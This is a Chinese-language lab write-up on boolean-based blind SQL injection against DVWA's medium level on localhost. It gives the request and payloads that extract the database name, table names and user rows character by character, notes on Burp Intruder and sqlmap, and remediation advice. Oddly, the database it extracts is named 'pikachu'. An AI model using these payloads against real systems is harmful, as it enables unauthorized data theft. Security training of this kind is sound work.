# DVWA SQL 盲注 Medium
# 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli_blind/

# 请求

```http
POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0
Cookie: PHPSESSID=xxxxxxxxxxxxxxxxxxxx; security=medium
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

id=1+and+1%3D1&Submit=Submit
```

# Payload
```
1'#           #无报错，返回 MISSING：说明是盲注
1 and 1=1     #闭合成功，exists in the database. → 实际查询 WHERE user_id=1 AND 1=1，恒真
1+and+length(database())=7        #数据库长度为7 → 实际查询 WHERE user_id=1 AND length(database())=7
1+and+ASCII(substr(database(),1,1))=112        #这次用ASCII码的方式绕过112为p，库名为pikachu → 实际查询 WHERE user_id=1 AND ASCII(SUBSTR(database(),1,1))=112，逐位猜库名第一个字符
1+and+(select+count(table_name)+from+information_schema.tables+where+table_schema=0x70696b61636875)=2
#由于有转义将库名用16进制的方法绕过 → 实际查询 WHERE user_id=1 AND (SELECT COUNT(table_name) FROM information_schema.tables WHERE table_schema='pikachu')=2，猜库里表的数量
1+and+length((select+table_name+from+information_schema.tables+where+table_schema=0x70696b61636875+limit+1,1))=5
→ 实际查询 ... AND LENGTH((SELECT table_name ... LIMIT 1,1))=5，取第二张表名并猜其长度
1+and+ASCII(substr((select+table_name+from+information_schema.tables+where+table_schema=0x70696b61636875+limit+1,1),1,1))=117            #表名users → 实际查询 ... AND ASCII(SUBSTR((SELECT table_name ... LIMIT 1,1),1,1))=117，逐位猜第二张表名第一个字符 117=u
1+and+(select+count(*)+from+pikachu.users)=5    #列个数 → 实际查询 WHERE user_id=1 AND (SELECT COUNT(*) FROM pikachu.users)=5，猜 users 表的记录行数
1 and ASCII(substr((select user from users limit 0,1),1,1))=117
```

# 关键响应
```
true : User ID exists in the database.
false: User ID is MISSING from the database.
```

# 总结

- 盲注没有数据回显、没有报错，只能通过 true/false 两种响应判断。
- `length` 问长度，`substr` 问第几位是什么字符，`limit` 换行，`count` 问数量。
- Burp Intruder 用 Cluster Bomb：位置 1 跑字符位置，位置 2 跑候选字符。
- 手工跑通后可以再用 `sqlmap --technique=B` 提高效率。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用预编译占位，id 按整数绑定。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **最小权限**：数据库账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
4. **统一响应/错误消息**：exists / missing 用同一文案或统一错误页，减少 true/false 差异；这是纵深防御，不是根本修复。
5. **WAF/日志**：拦截 `union select`、`information_schema`、`substr`、`length` 等特征并告警，作为额外一层。